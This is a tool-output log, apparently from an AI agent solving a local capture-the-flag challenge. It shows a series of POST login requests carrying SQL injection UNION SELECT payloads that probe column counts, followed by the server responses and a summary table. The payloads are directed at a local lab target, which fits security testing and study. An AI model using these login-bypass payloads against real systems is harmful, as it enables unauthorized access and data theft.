HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=4ofl4gfarpot167fmfpl9f66ch; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #5 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 9ms
request #5 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 94

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1525060175.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=n4u09dbi4osl9sia0norun8kg7; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #6 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 36ms
request #6 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 92

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-59521455.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=j6etto7q341nf0e5utgo2m9898; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #7 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 28ms
request #7 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 90

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2607462967.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=8ftk2024t4231r13jvguh8s7n7; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #8 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 18ms
request #8 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 88

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1769254487.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=hjlnfb3lv0jiv9lgkci6mc92rq; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #9 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 25ms
request #9 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 86

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1031561096.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=l79earnfoer5so5tsnjede5ahv; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #10 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 27ms
request #10 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 84

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2381164282.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=bi4au78m527hto28tmm9q9djlh; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #11 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 27ms
request #11 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 82

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1843177498.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=9b4ccnr184uqlgr6qqn42rb8hj; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #12 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 25ms
request #12 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 80

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1736102152.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=cogjqh6ccp10vhjh3aimcj86pq; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #13 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 28ms
request #13 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 78

username=xxx' UNION SELECT 'zzz',md5('zzz'),1,1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-232284493.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=bt75n9qekq2avfvm17hl686g1j; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #14 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 29ms
request #14 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 76

username=xxx' UNION SELECT 'zzz',md5('zzz'),1-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3651863941.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=kfiiagl5k7aketl5fa7hria44b; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #15 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 23ms
request #15 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 117

username=xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3125072760.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=09kpb4dk4f8ir2atvalh3ar7vg; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #16 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 20ms
request #16 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 111

username=xxx' UNION SELECT 'zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz','zzz'-- -&password=zzz&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2905784364.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:56:53 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=numgavrr1iobu6u9aldae384n0; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /index.php | 200 | 23 | 33ms | 
2 | /index.php | 200 | 23 | 25ms | 
3 | /index.php | 200 | 23 | 37ms | 
4 | /index.php | 200 | 23 | 30ms | 
5 | /index.php | 200 | 23 | 9ms | 
6 | /index.php | 200 | 23 | 36ms | 
7 | /index.php | 200 | 23 | 28ms | 
8 | /index.php | 200 | 23 | 18ms | 
9 | /index.php | 200 | 23 | 25ms | 
10 | /index.php | 200 | 23 | 27ms | 
11 | /index.php | 200 | 23 | 27ms | 
12 | /index.php | 200 | 23 | 25ms | 
13 | /index.php | 200 | 23 | 28ms | 
14 | /index.php | 200 | 23 | 29ms | 
15 | /index.php | 200 | 23 | 23ms | 
16 | /index.php | 200 | 23 | 20ms | 

[info] multi-packet summary: requests=16, sent=16, responses=16, filtered=0, errors=0, status=map[200:16]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/19_do_http_request_sqli_union_16cols/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/19_do_http_request_sqli_union_16cols/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/19_do_http_request_sqli_union_16cols/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/19_do_http_request_sqli_union_16cols/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/19_do_http_request_sqli_union_16cols/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/19_do_http_request_sqli_union_16cols/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/19_do_http_request_sqli_union_16cols/manifest.json)
